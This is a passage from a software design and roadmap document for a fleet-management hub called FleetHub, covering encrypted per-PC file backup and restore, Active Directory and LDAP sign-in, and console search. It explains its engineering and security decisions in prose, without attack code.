  treated as a literal**: `%Userss%` would otherwise match nothing, forever, with a green
  run beside it. Excludes take the same tokens plus globs (`**` crosses folders); excluding
  a folder excludes its contents.
- **A `path_list` settings type.** `str_list` was wrong twice here — it rejects an empty
  list (a legitimate exclude list) and *lowercases every entry*, which would hand back
  `c:\users\%users%\desktop` after you typed it.
- **Backup Settings tab** (third tab on the Backups page): the fleet policy, the token
  reference, and a **live preview against a real machine** using the profiles its agent
  reported over the heartbeat. A pattern you cannot see the effect of is one you cannot
  trust, so the preview also names the problems — "carol has no %Documents% folder
  recorded" beats an empty list.
- **Per-machine overrides** (`backup_machine_config`) and a machine-page **Backup tab**.
  Path lists are **additive** to the fleet policy; only enabled/destination override.
  A machine that has merely *reported profiles* is not treated as an exception.
- **Chains, manifest and scheduler.** `backup_file_sets` + `backup_files` record one row
  per file *version*; `plan_next_run` forces a full every `files_full_every` runs;
  `files_tick` dispatches per machine on the same claim-then-queue discipline as deploys.
- **Offline machines catch up instead of losing a night** (hub 1.32.0). The roster now
  carries each machine's online status and `files_dispatch_once` refuses to queue for a
  machine that cannot answer. That is a *fix*, not a refinement: `start_file_run` stamps
  `started_at`, and `files_due_at` anchors on the newest attempt — so dispatching into
  the void reset the machine's clock and pushed the next real attempt out by a whole
  interval, meaning a laptop closed at 03:00 missed that night **and the following one**.
  It also burned the six-hour pre-signed upload URL minted alongside it. Because due-ness
  is persistent state, doing nothing while a machine is unreachable leaves it due, and
  the first pass after it reappears (≤ 1 tick, so a minute) backs it up.
- **"Back up now", per PC and fleet-wide** (hub 1.32.0). The button records a *request*
  (`backup_machine_config.run_requested_at`) and then tries to dispatch it, rather than
  talking to the machine. The indirection is the feature: pressing it on a laptop that is
  shut in a bag returns "queued — it will back up when it comes online" instead of an
  error or a command that expires unseen fifteen minutes later. One flag per machine, so
  the button is idempotent; cleared only once a real command exists, so a failure retries.
  Manual requests are dispatched **before** scheduled ones, and beat the interval — the
  moment someone presses it is usually just before a risky change, which is exactly when
  "backed up an hour ago, nothing to do" would be the wrong answer.
- **`backup.files_max_concurrent` (default 3).** Catch-up creates the herd this guards
  against: forty laptops that were off all weekend return within minutes of each other on
  Monday and would otherwise all push at once. Counted from `running` run rows rather
  than a counter, so a hub restart mid-pass cannot leak capacity, and `files_tick`
  retires abandoned runs *before* dispatching so one dead agent cannot permanently shrink
  the fleet's backup capacity. 0 disables the limit.
- **Cancel, per PC and fleet-wide** (hub 1.33.0). The honest part of the design is that
  cancel means three different things depending on how far the backup got, and the API
  says which happened rather than pretending it is one thing: a *queued request* is
  dropped; a *dispatched-but-unclaimed* command is expired via
  `fleet.cancel_command_if_pending` — a conditional `UPDATE ... WHERE status='pending'`
  that closes the race with `claim_commands` — so the PC never starts; a run the agent
  has **already claimed cannot be recalled** (claiming is at-most-once, there is no back-
  channel), so the run is marked `RUN_CANCELLED` to free its throttle slot and discard
  its result, but the PC finishes the pass it is in. A cancelled run stays terminal, so
  it stops counting against the throttle and anchors the due clock the same way a
  finished one does — a cancelled machine waits for its next cycle instead of
  re-dispatching on the next tick. The eventual late result is dropped by
  `ingest_file_result`, which also **best-effort deletes any object the cancelled run
  uploaded** — nothing in `backup_file_sets` would ever reference it, so rotation (which
  reads the DB) would never reap it, and a cancel that leaked one orphan per use is not a
  cancel anyone should trust.

**Fixed here** — `files_dispatch_once` could start a **second concurrent backup** on a
machine already running one. A manual request deliberately bypasses the interval check
(that is what makes "Back up now" work an hour after the last run), but "already running"
is not a due question, so a request landing mid-run slipped straight through and
dispatched again — two VSS snapshots and two archives racing into the same chain. Dispatch
now skips any machine with a `RUN_RUNNING` file run and leaves the request pending, so it
is served on the next tick after the current run ends. Found by the cancel tests, which
accumulated the duplicate runs the old path allowed.

**Fixed here** — the machine Backup tab's **"Follow the fleet policy"** option had never
worked. `set_machine_config` reads `None` as "leave this field alone" (so a caller can
toggle one field without resending the path lists), but the console sends exactly that
for "follow the fleet" — so once a machine had been opted out it could never be opted back
in from the UI, and the new "Back up now" refused it forever with "file backups are turned
off for this machine". `False` is a real setting, so there was no natural empty value to
use: `backups.FOLLOW_FLEET` is now the sentinel that clears the override, and the web
layer translates an explicit JSON `null` into it while a *missing* key still means "leave
alone".
- **`rotate_chains` — the sharp edge.** The hub-DB rotation counts objects, which here
  would happily delete the full that four incrementals depend on. Rotation therefore works
  in whole chains, and orders them by `(created_at, rowid)` — the rowid tiebreak is
  load-bearing, since two chains written in the same second would otherwise order
  arbitrarily and rotation could delete the newer one.
- **Upload brokering without giving agents the credential.** S3 → a hub-minted pre-signed
  PUT scoped to `<prefix>/machines/<machine>/…`; WebDAV → the agent PUTs to the hub, which
  streams it onward (minting a scoped WebDAV credential needs provider-specific admin APIs
  that do not generalise). The object key comes from the run row, never the agent's report.
- **Per-machine derived keys** — `HKDF-SHA256(master, "fleethub-backup-machine:<name>")`.
  An agent must hold the key it encrypts with, so handing over the *master* would mean one
  stolen laptop decrypts the hub-database backup and every other machine's files. Restore
  stays one argument because the envelope header names the machine and the master
  re-derives.
- **`BackupEnvelope.cs`** — FHBK1 in C#, verified against Python-sealed fixtures **in both
  directions** (the agent tests read `tests/fixtures/*.fhb`; `test_backups.py` reads the
  `from-agent.fhb` they write). Two crypto implementations of one format drift silently,
  and the way you find out is a backup that will not restore.
- **`PathExpander.cs`** — the grammar against real registry data, driven by the same
  `backup_path_vectors.json` the Python tests use, so the console's preview and the
  machine's actual walk cannot disagree. Reads each user's *User Shell Folders*, and for
  users who are not signed in **temporarily mounts their NTUSER.DAT** (`HiveMount.cs`,
  SeRestorePrivilege as SYSTEM) — without that, every logged-off user's redirected folders
  would be unresolvable, which on a shared PC is most of them. A folder that cannot be
  resolved is reported MISSING, never defaulted to `<profile>\Desktop`, because the guess
  is what produces the empty-stub backup.
- **`VssSnapshot.cs`** — `Win32_ShadowCopy.Create(volume, "ClientAccessible")` via WMI.
  **`vssadmin create shadow` is deliberately not used: it is Server-only.** Snapshot
  failure is skip-and-report — the run continues against the live filesystem and names
  what it could not read, because a machine that backs up 99% and says so beats one that
  backs up nothing and explains why. Snapshots are deleted on dispose; a leaked one eats
  the volume's shadow storage and silently destroys the user's own restore points.
- **`BackupFilesExecutor.cs`** — expand, snapshot, walk, pack, upload, report.
  **Reparse points are never followed**: a profile contains junctions pointing at their own
  ancestors, so following them is an infinite walk that fills the disk — not hypothetical,
  it is the first thing that happens on a real profile. Change detection is size+mtime
  against a local per-chain manifest cache (hashing every file nightly would read the whole
  profile off disk to learn that nothing changed); the hash is computed only for files
  being uploaded. **A missing or mismatched cache forces a full and says so**, because an
  "incremental" against a chain the agent cannot see would be recorded by the hub as
  complete and discovered at restore.
- **tar → gzip → envelope, streamed through a pipe** rather than staged twice on disk.
  Tar specifically so `restore_backup.py` unpacks it with stdlib `tarfile` — a machine's
  backup stays recoverable with no hub and no agent, the same property #1a insisted on.
  Verified end to end: the C# tests write an archive, `test_backups.py` decrypts it with
  the master key and unpacks it with `tarfile`.
- **`BackupProfileReporter.cs`** — profiles ride the heartbeat, but only on change
  (content-hashed, hourly rescan, off the heartbeat's code path) so discovery can never
  delay a heartbeat into the hub's 90-second offline window.

**Restore (hub 1.30.0 + agent 3.9.0):**

- **A manifest browser, a folder at a time.** `manifest_listing` derives folders from the
  paths beneath them and returns one level per request, because a profile is 100k–500k
  files and the shape that works on a demo fleet — fetch everything, filter in the browser
  — is the shape that times out on a real one. What it lists is what is **recoverable**,
  not what was ever backed up: deleted files and rotated-away chains are already gone from
  the answer, so nobody is offered a restore that 404s. `?search=` spans folders for the
  case where you know the filename and not the path.
- **`plan_restore` resolves a selection against the manifest, hub-side.** A ticked folder
  cannot be expanded in the browser (it has only seen the folders someone clicked into)
  nor by the agent (the folder is usually gone — that is why someone is restoring it).
  Matching walks each row's ANCESTORS against the selection set rather than testing every
  selection against every row: with a 400k-row manifest and a few hundred selections the
  latter is tens of billions of comparisons. **A selection matching nothing is named back
  to the operator**, never silently dropped.
- **The plan lives in the database; the command carries an id.** `fleet.create_command`
  audits its params verbatim, so putting a 40,000-file list in them would write a
  multi-megabyte audit row per restore — into the database that is itself backed up — with
  **the decryption key in it**. The agent fetches the plan from an authenticated endpoint
  instead, which also means download URLs are minted at fetch time rather than dispatch,
  so a command picked up after a weekend offline does not wake up holding expired
  pre-signed links.
- **Download brokering mirrors upload exactly**: S3 → a pre-signed GET per archive;
  WebDAV → proxied by the hub. The agent names *"archive 2 of restore X"* and the hub
  resolves it against the stored plan — an agent-supplied object key would let any
  enrolled machine read any archive in the bucket, which here is a data breach rather than
  a corrupted manifest.
- **`RestoreFilesExecutor.cs`** — fetch plan, download one archive, decrypt, unpack only
  the wanted members, delete it, next. One at a time because a chain can be hundreds of
  gigabytes and a restore needing space for all of it at once fails on the machine that
  needed it most. Targets are resolved **before** the download, so an archive whose files
  all already exist is never fetched — on a re-run of a partly-failed restore that is most
  of them.
- **A partial restore is a FAILURE carrying the counts**, not a green row. "Restored 900
  of 1000 files" needs a human to look at which 100, and success means nobody ever does.
- **Cross-machine restore** (replacing dead hardware) is authorised at **both ends**:
  reading PC-3's files and writing them onto PC-9 are separate things to be allowed to do.
  The target agent is handed the *source* machine's derived key — a deliberate, audited
  widening of blast radius, and the entire point of "restore to a different machine".
- **`restore_backup.py --list/--extract`** — the console's restore button minus the
  console, for when the hub is gone or someone wants one file without pushing it onto a
  PC. Refuses to extract a hub-database artifact rather than handing it to `tarfile` and
  reporting a confusing parse error, and refuses any member that would escape the target
  folder (the classic tar traversal, on a file that came back over the network).
- **`archive_member()` is a second shared contract**, alongside the path grammar: the
  agent names tar members, and the hub names them again when planning a restore of an
  archive it never wrote. Drift there is not a crash — it is a restore that downloads the
  right archive, matches nothing, and reports every file missing. Both sides are tested
  against the `"members"` vectors in `tests/backup_path_vectors.json`.

**Download, and the end of the silent restore (hub 1.116.0):**

- **A restore that never reported left a row saying `running` — for a day.** The row is
  opened before the command is queued and closed only when the agent POSTs a result, so
  every path that ends without that POST was invisible: a command that expired unclaimed,
  one the agent failed outright, and — the one that actually bit — one whose plan the hub
  refused, which `RestoreFilesExecutor` deliberately reports against the COMMAND and not
  the restore. Three different failures, one indistinguishable spinner, and
  `expire_stale_restores` only noticing 24 hours later with "never reported a result",
  which is true and tells nobody anything. `reconcile_restores` closes a restore from its
  command's terminal status and the agent's own log, on the same `files_tick` pass as the
  other sweeps and **before** the 24-hour one, so the real reason wins over the timeout's.
  It works against agents already in the field, which is the point of putting it hub-side.
- **A destination that no longer exists is refused at the console, not at the agent.** A
  per-machine `destination_id` outlives the destination it names — `delete_destination`
  clears the hub schedule and keeps run history, and nothing walks the per-machine
  overrides — and `start_restore` only checked that the field was *set*. So the restore was
  created, the command queued, and the hub refused the agent's plan into a command result
  no operator reads. Existence is now checked where a 400 lands in front of the person who
  pressed the button. Deleting a destination still deliberately leaves the overrides alone:
  they are the record of where a machine's archives actually went, and silently repointing
  a machine at nothing is how a fleet stops being backed up without anyone being told.
- **`FetchRestorePlanAsync` returns why, not just null.** The refusal is the one failure an
  operator cannot see from the console, so the status code and the hub's sentence go into
  the command output the restore row is now reconciled from — 404 (aimed at a machine name
  this agent is not enrolled under), 409 (already finished) and the hub's own 400 (a
  destination that no longer exists, a missing master key) need three different things done
  about them, and only the 400 is terminal.
- **Download the files instead of pushing them onto a PC.** `restore_backup.py --extract`
  already served "somebody wants one file without pushing it onto a machine", but only for
  whoever holds the master key and a shell on the hub. The hub does the unpacking itself
  now: it already holds the master key and already brokers every upload, so the only new
  part is a tar walk — and the answer arrives on a machine that is not the one in trouble.
  No agent, no online PC, no overwrite decision. One file comes back as itself; anything
  more comes back as a zip.
- **Streamed end to end, never spooled.** Destination response → envelope reader → gunzip →
  `tarfile` in stream mode → the socket, one pass and a buffer's worth of memory. An
  archive is routinely gigabytes and the hub's disk holds the database everything else
  depends on, so buffering here would make "recover a folder" a way to fill the volume.
  The zip is written to a deliberately **unseekable** sink so Python emits data descriptors
  instead of seeking back to patch local headers — which is also the regression to watch
  for, because it produces a file that downloads perfectly and will not open.
- **The selection is resolved by `plan_restore`, the same function the restore uses.** A
  ticked folder has to mean the same set of files whether it is pushed onto a PC or pulled
  into a browser; a second matcher would be a second set of rules to learn and to keep in
  step. Only the caps differ, and they bound the transfer rather than what is recoverable.
- **Gated and audited exactly like a restore.** `manage_backups` plus scope on the source
  machine, and a `backup_download` row at security level on every single call — this is the
  one place in the product where a user's actual documents leave the fleet. Audited with
  the SHAPE and never the file list, for the same reason a restore is.
- **A machine's own file listing is not trusted to name the download.** The one file's name
  is the tail of a manifest path, which is the agent's report of what it backed up, and
  `backup_paths.normalize()` leaves control characters where it found them — so a name
  ending in a CR LF would have reached the `Content-Disposition` header and let an enrolled
  machine write headers on the hub's behalf. `download_filename()` sanitises, and it does so
  where the name is built rather than at the header, so the preview's `filename` and the
  saved file agree. Accented letters survive deliberately: a file named in Spanish is the
  normal case here. `hub/apkhost.py` had already declined to echo even an *operator*-supplied
  name into that header, and a machine's listing is the less trusted of the two.
- **The preview refuses whatever the download would.** The download is a navigation, so its
  error body lands in place of the whole console — which is the entire reason the preview
  exists. A preview that reads only the manifest would happily price up a machine whose
  destination has been deleted, so both go through one `_readable_destination()` rather than
  a check repeated twice: what matters is that the two answers agree.
- **Row actions, reachable with a left click.** The browser offered one gesture per row —
  tick the checkbox — and every verb was a form below the table, so "get me that one file"
  meant a tick, a scroll, a target machine, a folder and an overwrite decision. Rows now
  carry the Files tab's menu, opened by the row's own button *and* by a right-click, since
  an operator who lives in the Files tab will reach for the second and everyone else needs
  the first. The status line moved out of the selection bar at the same time: a restore that
  started successfully cleared the selection, the bar fell back to its "tick something"
  branch, and the line saying what had been queued — including the folders that matched
  nothing — was written into a node that was never rendered.

**Fixed here** — `rotate_chains()`'s non-atomic deletes. The old code deleted every object
in a doomed chain and then every DB row, so a `client.delete()` failure in between left
archives gone from storage while the manifest still listed the whole chain as restorable.
The fix is structural rather than transactional: archives are deleted **newest sequence
first, the full LAST**, so a partial failure leaves a *prefix* of the chain — which is
still a valid, restorable chain describing an older moment — and each archive's manifest
rows are dropped immediately after that archive is actually gone. A partly-deleted chain
is simply still over the limit, so the next pass finishes it; no list of pending deletions
has to be kept anywhere.

**Considered and deferred — content-addressed blobs instead of chains.** Store each file
at `blobs/<sha256>` (encrypted) and make a snapshot nothing but a manifest of path → hash,
refcounting blobs exactly as `packages.py` already does for installer payloads. This
removes the full/incremental distinction entirely: every snapshot is independently
restorable because a "full" costs nothing extra when the unchanged blobs already exist, so
chains — and `rotate_chains` with its whole class of bugs — disappear. Static data would be
stored once ever rather than once per chain (in the worked example above, the 200 GB static
column becomes 50 GB), retention stays hub-side (delete a snapshot, GC unreferenced blobs),
and it needs no provider features so WebDAV behaves identically. It does *not* help a large
file that rewrites daily — that needs block-level chunking, a much bigger jump. Deferred
because it is a genuine rearchitecture plus a GC pass, and the chain design is built and
tested; revisit if chain fragility or static-data duplication becomes the real cost driver
in the field.

A related idea was rejected outright: **per-file objects at stable keys, letting S3
versioning be the retention mechanism.** It collapses on object count (100k–500k files per
profile, billed per PUT), per-file envelope overhead (~400 bytes of header on a 2 KB file),
Windows paths not mapping cleanly to S3 keys (case sensitivity, backslashes, the 1024-byte
limit — you end up hashing the path and still needing the manifest, so none of the
complexity is actually saved), and being S3-only, which would mean two backup engines
split by destination kind and retention moving out of the FleetHub console into the
provider's. If the storage model ever changes it should be a migration with a cutover, not
a user-selectable mode — two engines would mean every restore path supports both forever.

**Bucket versioning (S3/MinIO), if you enable it:** every archive gets a unique
timestamped key and is never overwritten, so versioning has no history to track and does
not protect the archives. What it *does* change is rotation — a `DELETE` on a versioned
bucket writes a delete marker instead of freeing bytes, so `files_keep_chains` becomes
"N chains visible, unbounded chains billed". **Pair versioning with a lifecycle rule
expiring noncurrent versions**, or storage grows forever while the console reports steady
state. Versioning is worth having only as a short (2–3 day) undo window against a
hub-side rotation mistake — never as the retention mechanism, since lifecycle rules
delete by count or age and are chain-blind, which is the exact bug `rotate_chains` exists
to prevent.

- **Storage: both S3-compatible and WebDAV, Admin's choice per destination.** An Admin can
  configure more than one destination, each typed `s3` or `webdav`. Credentials live in
  `.env`-backed secret storage (never in the `settings` table), referenced by an opaque
  destination id.
- **Credential scoping so no agent can touch another machine's backup**: for an S3
  destination, the hub holds the master key and mints short-lived **pre-signed PUT URLs**
  scoped to `backups/<machine>/...` on request. WebDAV has no native pre-signed-URL
  concept, so the equivalent there is a **per-machine subfolder + credential** minted/
  rotated by the hub.
- **Encryption: client-side, on the agent, before upload.** The agent encrypts each file
  with key material fetched over the authenticated channel before it ever leaves the
  machine — the storage provider only ever sees ciphertext. **Sharpest edge of this
  design**: the hub becomes load-bearing for restore, since losing its key material means
  losing the ability to decrypt existing backups. That key material needs its own durable-
  backup story (e.g. folded into the hub DB backup itself, or a separate documented
  export) — this must be designed explicitly, not left implicit.
- **Locked/open files: VSS shadow copy.** Before walking configured paths, the agent
  creates a Volume Shadow Copy and reads from the snapshot, so an open Outlook PST or a
  file the user has open is still captured consistently.
- **Hub DB backup**: scheduled `VACUUM INTO` (never a raw file copy — the DB is WAL and
  written live) → gzip → client-side encrypt → HTTPS PUT to a configured destination, with
  rotation.
- **Per-PC file backup**: agent walks configured paths, builds an incremental manifest
  (hash/mtime) to skip unchanged files, encrypts, and uploads straight to the destination.
- **Restore: hub-brokered, to a machine.** An operator browses a machine's backup manifest
  in the UI and picks "restore to `<machine>`" (or a different target, e.g. replacing
  hardware). The hub mints a scoped download (or WebDAV read credential) and supplies the
  decrypt key over the authenticated channel; the agent pulls the files, decrypts, and
  writes them to the original or an operator-chosen path.

*(The three parameters this spec left open were resolved as described above: count-based
retention — generations for the hub DB, whole chains for machine files; no resumable
upload, because a partial object in the bucket is indistinguishable from a good one, so
the artifact is built locally and PUT in one shot; and VSS via `Win32_ShadowCopy.Create`
with skip-and-report on failure.)*

---

## ✅ 4. Active Directory integration   ·   login 1.44.0, group mapping 1.49.0, LDAP sync 1.50.0

**Hybrid directory**: login via **Entra ID (OIDC)**, OU/computer data via **on-prem LDAP**
(Entra has no classic OUs, which is why OU targeting has to come from the on-prem side).

**✅ Login — built (hub 1.44.0).** Delivered more generally than specified: rather than a
second *Entra* registration, sign-in is **pluggable OIDC** (`OIDC_ISSUER` + client
id/secret, discovery via `/.well-known/openid-configuration`), so Entra, Okta, Authentik
and Keycloak are all a `.env` edit rather than a release. Google keeps its own
registration; the hub refuses to boot with no provider at all. The session's user shape is
unchanged, and `_complete_login` is shared by every provider so the authorization
decision, the audit identity and the users-directory upsert cannot differ by which button
was pressed. `permissions.email_from_claims` falls back to `preferred_username`/`upn`
(Entra omits `email` in many tenants) but only when the value looks like an address — a
bare `administrator` would otherwise collide with a granted mailbox name.

**✅ Authorization: directory group → Permission Group mapping — built (hub 1.49.0).**
The `ad_group_dn` column that shipped unused in 1.26.0 is now live: a group names
directory groups alongside emails, and membership in one grants that group exactly as
email membership does (same union semantics, same audit trail). Resolved parameters:

- **Tokens are opaque, matched casefolded-exact.** Entra sends group object GUIDs, ADFS
  and on-prem issuers send DNs, others send names — one comparison rule covers all three
  without a mode flag, which is what the column was left opaque for. Exact and never
  prefix/substring: a loose match here silently hands a stranger an operator's
  capabilities, and nothing in the UI would look wrong. Claims read are `groups`, `roles`
  and `wids`, unioned, because which claim carries membership is per-issuer and not
  something an admin should have to know.
- **The session carries the INTERSECTION of claimed and mapped, not the full claim.**
  Load-bearing rather than an optimisation: Flask sessions are signed cookies with a ~4 KB
  budget and a user in 200 Entra groups is ~7 KB of GUIDs — i.e. it would break sign-in
  for precisely the most-privileged accounts. A claimed group nothing maps can never
  affect authorization, so dropping it at the door loses nothing and bounds the session by
  the admin's own config. The cost is that a *newly added mapping* needs a fresh sign-in,
  which a new directory *membership* would have needed anyway.
- **Group-claim overage is reported, never silently refused.** Entra stops emitting
  `groups` past ~200 and sends a Graph pointer this hub does not follow. That is
  indistinguishable downstream from "in no mapped group", and only one of the two is a
  misconfiguration — so the refusal names the actual cause instead of leaving an admin
  debugging a correct mapping that appears to do nothing.
- **Discovery is solved in the UI, not the docs.** The group editor lists the tokens the
  admin's *own* sign-in carried (display-only, gated on `manage_permission_groups`,
  truncated), click-to-add. Otherwise configuring this means a trip to the Entra portal to
  copy a GUID, with no way to tell which claim your tenant actually emits.

**Deviation from the spec below, deliberate:** the spec said an identity matching no
mapping should be *admitted* with zero groups. It is still **refused**, as before. The two
outcomes are functionally identical — neither can read or do anything — so the refusal was
kept for being the one that tells the operator and their admin what is wrong, and because
softening it would weaken an existing control for no gain. Revisit if an empty dashboard
turns out to be the better support experience.

`members_of_machine()` is knowingly incomplete and cannot be otherwise: it answers "who
has access **by name**", and cannot enumerate a mapped directory group's members, because
the hub never queries a directory for *users* — it only ever learns that one person is in
one group, at their sign-in.

**✅ Machine ↔ AD computer sync + `ad_ou` scope mode — built (hub 1.50.0).**
`directory.py` (model, flask-free) + `directory_web.py` (status, OU list, "sync now"), a
Settings → Active Directory tab, `directory.*` settings, an `ad_unmatched` alert kind, and
the third machine-scope mode in the permission-group editor. Resolved parameters:

- **`ldap3`, imported lazily.** The one dependency taken purely for this feature. LDAP is
  a real ASN.1/BER protocol over TLS — not the SigV4 situation, where hand-rolling ~100
  lines of `hmac` beat taking 80 MB of botocore. It is pure Python (~1 MB, no compiler),
  and `directory.py` imports it *inside the connect path*, so a hub that never turns AD on
  neither needs it installed nor pays the import. Missing-with-the-feature-on is reported
  as a configuration error with the install command, not a crash loop.
- **Paging strategy (the roadmap's open question): always paged, no exceptions.** AD's
  default `MaxPageSize` is 1000 and it does **not** error when a search exceeds it — it
  returns the first page and a referral. An unpaged search on a 2000-computer domain would
  therefore sync half the fleet, mark the other half as having no AD object, and raise a
  review alert on a thousand healthy machines, with nothing in any log to say why.
- **`owner`/`last_logon_user` (the other open question): split, honestly.** `owner` comes
  from `managedBy` (stored as the leaf CN, since showing an operator a full DN where a name
  belongs is not an improvement on showing nothing). **`last_logon_user` was NOT
  implemented, because it is not an AD attribute** — `lastLogonTimestamp` is when the
  *computer account* authenticated, which is a different fact, and is stored as
  `ad_last_logon`. A real last-logged-on *user* needs an agent-side signal; noted, not
  faked.
- **The join is hostname-based**, leading DNS label, case-insensitively, `dNSHostName`
  preferring `name` — consistent with the existing hostname-primary-key model. Two AD
  objects claiming one hostname (a re-join that left the old account behind) uses the first
  and reports the collision, so the OU cannot flip between syncs.
- **AD is authoritative for AD's fields and nothing else.** No machine records are ever
  created from the directory — AD computers without the agent are counted (a useful
  number) and otherwise ignored, because inventing machines from AD fills the console with
  rows that never report. Conversely a machine leaving AD has its AD fields **cleared**:
  a stale OU on a deleted computer account would keep granting access through an OU-scoped
  group indefinitely, with nothing on screen to suggest it.
- **`ad_ou` scope resolves at cache-build time, not per request.** Safe for exactly one
  reason, made explicit in the code: only a directory sync can change which machines are
  in an OU, and `sync_once` invalidates the permissions cache when any machine's OU
  actually moved (and only then — firing every pass would dump the cache hourly for
  nothing). **Containment is component-wise**, so a parent OU covers nested children while
  `OU=Clinical` never captures `OU=NotClinical` — a string `endswith` here is an
  access-control bug, not a display one.
- **Cleartext binds refused by default**, and the refusal lives in `validate_config()`
  ahead of the library import — a safety check must not be reachable only on hubs that got
  a dependency right. Found by a test that asserted on the message: with `ldap3` absent,
  four config-validation checks had been passing on the *import* error instead.

**Fixed in 1.63.0 — the Active Directory tab never rendered its own fields.** `directory`
was in `settings.SECTIONS` and had a tab in `settings.html`, but was missing from
`settings.js`'s `panels` map, and `applySchema` skips a section whose panel it cannot find.
So the tab existed, showed `settings-directory.js`'s status card, and rendered none of the
`directory.*` fields — the server, the bind DN, the search base, the cadence, TLS
verification — meaning AD could not actually be configured from the console at all. This is
the identical failure the `remote` section had before 1.40.0, which is why the fix comes
with a test: `test_settings.test_every_section_has_somewhere_to_render` now asserts both
halves for every section, with `deploy`/`backup`/`firmware` listed as deliberate exceptions
(their knobs are edited on their own pages). "No tab" now has to be a decision somebody
made rather than something that happened.

**Not covered by tests, and worth saying:** everything above is exercised against literal
LDAP entries through `sync_once(fetcher=...)`, with no directory and no `ldap3` present.
What that cannot cover is the ldap3 call itself — the bind, the TLS handshake and the
paged-search generator are a thin adapter that has never run against a real DC. Expect the
same shape of finding the TURN work produced on first contact with hardware.

- **Machine ↔ AD computer sync, on-prem LDAP.** Entirely opt-in and Admin-configured — if
  no AD is set up, nothing runs. The hub binds to a DC over LDAPS with a read-only service
  account and syncs computer objects, joining to `machine_info` by hostname (consistent
  with the existing hostname-primary-key + serial-based dedup/merge). When enabled,
  default cadence is **hourly**, and a machine with **no AD match raises a review alert**
  (same pattern as today's duplicate-serial alert) rather than silently sitting ungrouped
  — both the cadence and whether the alert fires are Admin-configurable, not hardcoded.
  New `machine_info` columns: `ad_dn`, `ou`, `ad_object_guid`, `owner`, `last_logon_user`.
- **Target actions by OU/group.** Once OU/group data is synced, a Permission Group's
  `machine_scope` gains a second resolution mode — "AD OU/group" alongside the v1 explicit
  list — so deploys and commands can target an OU the same way.

**✅ Active Directory sign-in over LDAP -- built (hub 1.181.0).** The login above assumed an
OIDC issuer in front of AD (Entra or ADFS). A domain with only domain controllers had no way
in, so the hub now takes a user name and password and checks them with an LDAPS bind
(`ldapauth.py` + `ldapauth_web.py`). Resolved parameters:

- **The login group is checked before the password, and is required.** A read-only service
  account searches for the account with `memberOf:1.2.840.113556.1.4.1941:=<group>` (nested
  membership) and enabled-only in the filter; the user's own bind happens only for an account
  that search returned. *Rejected:* binding as whoever typed their name and checking the group
  afterwards, which needs no service account but makes a public page a password oracle and a
  lockout button for every account in the domain.
- **Its own LDAP_* keys on Settings -> Sign-in (break-glass), not the `directory.*` sync
  settings.** Those are `manage_settings`, and the DC that decides who you are is the
  perimeter. Configured twice on purpose.
- **The hub must not lock domain accounts -- decided by AD's own count.** Before each user
  bind the service account reads the domain's `lockoutThreshold` / `lockOutObservationWindow`
  and the account's `badPwdCount` / `badPasswordTime`, and the hub refuses locally if one more
  failure (plus any still in flight) could reach the threshold. That covers failures the hub
  never saw (a phone with an old password), thresholds below 5 (DISA STIG: 3), and a hub
  restart. The count is per DC, so `LDAP_SERVER` should name one DC. **Backstop** when that
  read fails or there is no policy: 4 attempts per account (keyed on its DN, so every spelling
  shares one budget), then nothing until 70 minutes after the LAST one -- AD's reset rule,
  with 10 minutes' margin over the 60-minute policies it promises to cover, for bind latency
  and clock drift. Reserved before the bind under a lock, with in-flight attempts counted
  apart from settled ones, so neither concurrency nor a success landing mid-flight can
  overshoot. 20 failures per client (IPv4 address or IPv6 /64) in 15 minutes. *Rejected:* a
  sliding window (the first version) -- a patient attacker refills it one failure at a time
  while AD's count never resets; a budget per (account, address), which hands a distributed
  attacker the domain-wide lockout this exists to prevent; and the hub's own count alone (the
  second version), which a single outside typo or a STIG threshold defeats. *Accepted cost:*
  anyone who knows a member's user name can keep them out of THIS form by spending the
  attempts AD has left for them -- on an AD-only hub, the break-glass admins included.
- **Group DNs go out as the `groups` claim**, so the existing directory-group mapping applies
  unchanged and `_complete_login` stays the single authorization decision.
- **One message for every refusal**, the per-account block included, and never faster than
  0.75 s, so neither the page nor its timing tells an anonymous client which names are
  members. AD's sub-code (`data 52e`, `775`) goes to the log only.
- **Hand-written settings get the console's checks.** `authconfig.ldap_problem` runs at boot
  and per request, and `ldap3_connector` refuses a non-ldaps:// URL on its own as well: the
  first version validated only on a console save, so a hand-written `LDAP_SERVER=ldap://...`
  on a new Docker volume would have bound in cleartext.
- **Passwords go to ldap3 as bytes.** Given a str, ldap3 applies SASLprep (NFKC), which AD
  does not -- a correct password with a micro sign or a superscript digit was refused and
  counted towards lockout. And `envfile` now single-quotes any value .env cannot hold
  unquoted (` #`, leading quotes, edge spaces), which a person-chosen service password hits.
- **ldaps:// only**, with `LDAP_ALLOW_INSECURE` for isolated labs and `LDAP_CA_FILE` for an
  internal CA. *Rejected:* StartTLS (the same certificate requirement as LDAPS, for a second
  code path), Kerberos/IWA and NTLM (keytab and SPN, and neither survives the tunnel or proxy
  in front of most hubs).
- **The empty-password bind is refused before the DC is asked** -- an LDAP simple bind with a
  DN and no password is an unauthenticated bind, which many directories answer with success.

Same release: the Docker first-start trap. `example.env` told operators to keep provider keys
out of the host file, while a new volume's `/state/.env` was empty and the hub refuses to boot
without a provider -- so following the template produced a crash loop with no documented way
out. docs/installation.md now has the one-command fix, and the boot error points at it.

**Constraints**: this changes the security perimeter, so the break-glass rule above is
what prevents a misconfigured mapping from locking everyone out. On-prem LDAP needs
hub→DC network reachability plus a service-account secret in `.env`.

**Still to decide during implementation**: exact LDAP query/paging strategy; whether
`owner`/`last_logon_user` come from LDAP attributes or need a separate signal.

---

## ✅ 6. Search & pickers across the console   ·   hub 1.36.0 + agent 3.11.0 / companion 2.11.0

Built. The Asset Inventory page gained a search box and click-to-sort columns; the
Permission Groups editor's two pickers became real search-as-you-type comboboxes over a
single shared widget; and a new **Service Tag** identifier was added end to end. The open
parameters were resolved as:

- **Inventory search & sort are client-side**, over the rows `/api/machines` already
  returns (itself scope-filtered). The roadmap left server-vs-client open and preferred
  client-side until fleet size demands otherwise: filtering in the browser is instant and
  costs no round-trip per keystroke, and the roster is small. Search spans Name, Asset Tag,
  Serial and Service Tag; sort covers every column (name is the stable tiebreak, online
  sorts before offline, missing temps sink). **Sort persists in `localStorage`**
  (`fleethub.inventory.sort`) so it survives the 30 s auto-refresh and a reload.
- **The shared widget is `static\js\autocomplete.js`** — one combobox behind both pickers
  (and available to any future field). It builds options with `textContent`, race-guards
  async sources by request id, and — the load-bearing detail — mounts its listbox inside
  the input's own parent rather than `document.body`, because these pickers live in a
